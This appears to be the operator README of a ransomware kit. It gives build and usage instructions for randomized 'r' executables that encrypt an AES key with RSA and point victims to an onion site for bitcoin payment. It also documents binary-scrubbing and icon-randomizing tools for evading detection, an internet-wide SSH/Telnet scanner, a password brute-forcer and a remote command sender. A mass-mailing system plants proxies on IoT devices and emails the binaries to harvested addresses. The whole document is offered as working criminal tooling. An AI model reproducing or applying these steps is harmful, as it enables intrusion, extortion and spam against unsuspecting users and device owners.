Compile:
For open in Visual Studio - install Visual Studio 2015 and open \r_vs_sln\r.sln .
For clear projects - run \r_vs_sln\clear.bat .
Use only x86 platform type.

For complete bulds some r variants run "Developer Command Prompt for VS2015" and run in 
console "build_all_r.bat" or "build_all_and_zip.bat" for zip each 
version (don't forget clear \bin_r folder before compile).


Use some utilites:
-------------------r utils-------------------

for compile randomized r you need run /build_all_r.bat in Developer Command Prompt for VS2015. Compiled versions
of r placed in \bin_r

\bin\r_config.exe - for randomize each version of r. Creates config.h in r project directory (\r\config.h). 
	Needed r project directory in last argument. For detail info just run without arguments.
	Example use: "bin\r_config.exe" -m -n -h -o -b LANG_ENGLISH -k 600000 -u "my_onion_site.onion" -u "my_onion_site2.onion" "\r"

\bin\r_icon_randomizer.exe - Randomize icon for each version of r. Key -r used for randomize level. 
	Use: r_icon_randomizer.exe [-r <randomize level>] input_ico_file output_ico_file
	Example use: "bin\r_icon_randomizer.exe" -r 10 "r\Icon1.ico" "r\11.ico"

\bin\r_decript_key.exe - Decrypt/decrypt by RSA key, also get hash of string(Uses for get abusficated API). Uses on server with Wine.
	For detail info just run without arguments. Needed r project directory in last argument.
	Also can generate RSA public and private RSA keys. Public RSA key uses in r for encrypt AES-128 key.
	Example use: "bin\r_decript_key.exe" -d "asdsfdasfsfdsgvdfgfhfgjhghjghjdgjsdfgdfgdfg" "\r"

\bin\r_after_compile.exe - removes/change some info in exe file after compile.  
	Example use: "\bin\r_after_compile.exe" "\bin_r\r.exe" "\bin_r\r.exe"

\bin\scan_sniff.exe - Scan or sniff network. 
	Example use as global net scanner: "\bin\scan_sniff.exe" -s -q -i 50 -w 10  -psc 22 -psc 23 -psc 2222 -psc 2323
	Example use as single ip scanner: "\bin\scan_sniff.exe" -psc 22 -psc 2222 -a 1.2.3.4 -w 3000
	Example use as sniffer: "\bin\scan_sniff.exe" -s -r -psn 22 -psn 23 -psn 2222 -psn 2323

\bin\brut_ssh_telnet.exe - SSH and TELNET brutforce utility. Run as conveyor.
	Example use: echo "192.168.1.1 23" | "\bin\brut_ssh_telnet.exe" -r -s -pt 23 -pt 2323 -ps 22 -ps 2222 -et 3 -es 3 -n -c ~/pass.txt

\bin\cmd_ssh_telnet.exe - SSH and TELNET command sender. Run as conveyor.
	Example use: echo "192.168.1.1 23 login:pass arg1=arg_val" | "\bin\cmd_ssh_telnet.exe" -r -s -pt 23 -pt 2323 -ps 22 -ps 2222 -n -d -f "~/cmds_linux.sh"

\bin_r - directory with compiled versions of r.exe

-------------------emails sender utils-------------------

First you need some external utilites:
On Windows you need WinPcap. Download it and install.
On Windows and Linux you need python 3.7 or later.
	On linux type in terminal: sudo apt install python3.7
	On Windows go to python page download it and install.
Also you need mysql on Windows or Linux. 
	On linux type in terminal: sudo apt install mysql-server
	On Windows go to mysql page download it and install.

For send emails you need compile some randomized r in /bin_r (randomized versions r copy when \install_in_win.bat or /install_in_linux.sh)

/mail_sender/build_all_linux.sh - compile all mail sender utilites. You need g++ and gcc for compile(apt-get install -y gcc g++)
	Example use: \mail_sender\build_all_linux.sh

\mail_sender\build_all_win.bat - compile all mail sender utilites. You need Visual Studio 2015 or later version. 
  Run it only in "Developer Command Prompt for VS2015" or later ver.
	Example use: \mail_sender\build_all_win.bat

/mail_sender/install_in_linux.sh - install mail sender utils in linux(need root priveleges). Installed in "/etc/mail_sender" path. You need installed MySQL(sudo apt install mysql-server).
	Also you need python 3.7 or later(sudo apt-get install python3.7). Also you need compiled r.exe versions in \bin_r, configure and run build_all_r.bat in "Developer Command Prompt for VS2015".
	Example use: sudo /mail_sender/install_in_linux.sh
	Enter MySQL database IP address, MySQL login and MySQL password.

\mail_sender\install_in_win.bat - install mail sender utils in windows. Installed in "C:\mail_sender" path. You need installed MySQL(sudo apt install mysql-server).
	Also you need python 3.7 or later(sudo apt-get install python3.7). Also you need compiled r.exe versions in \bin_r, configure and run build_all_r.bat in "Developer Command Prompt for VS2015".
	Example use: \mail_sender\install_in_win.bat
	Enter MySQL database IP address, MySQL login and MySQL password.

-----------when emails sender utils installed-----------
	
On Linux:

/etc/mail_sender/bin/python/parse_emails.py - script for parse and load emails in database. if find .tar.gz then extract and parse it
	Example use: python /etc/mail_sender/bin/python/parse_emails.py "/dir/with/email files"

/etc/mail_sender/bin/start_mail_send.sh - start internet scan and internet sniff for send lproxy on IOT and route email traffic via them.
	Example use: sudo /etc/mail_sender/bin/start_mail_send.sh

/etc/mail_sender/bin/end_mail_send.sh - end internet scan and internet sniff.
	Example use: sudo /etc/mail_sender/bin/end_mail_send.sh

On Windows:

C:\mail_sender\bin\python\parse_emails.py - script for parse and load emails in database. if find .tar.gz then extract and parse it
	Example use: python C:\mail_sender\bin\python\parse_emails.py "/dir/with/email files"

C:\mail_sender\bin\start_mail_send.bat - start internet scan and internet sniff for send lproxy on IOT and route email traffic via them.
	If have restart scanning, then need in C:\mail_sender\bin_r files for send to users via emails.
	Example use: C:\mail_sender\bin\start_mail_send.bat

C:\mail_sender\bin\end_mail_send.bat - end internet scan and internet sniff.
	Example use: C:\mail_sender\bin\end_mail_send.bat

---------------------for install site------------------
On Clear Linux Server:

/site/r_init.sh - create server for get purchase. In /var/www/html/config.php set $configData['dest_wallet'] = "yourbitcoinaddress" to your bitcoin address.
	Copy /site/r_mount_encrypted.sh and /site/r_unmount_encrypted.sh to your home directory for mount encrypted disk file or unmount them.
	For get onion site address run: cat /var/www/tor/site1/hostname . You can use them for compile r.exe, just set -u "my_onion_site.onion" for run r_config.exe in build_all_r.bat .
/site/r_mount_encrypted.sh - If server was been shutdown then run this for mount encrypted disk with db.

/site/r_unmount_encrypted.sh - For unmount encrypted disk run this.


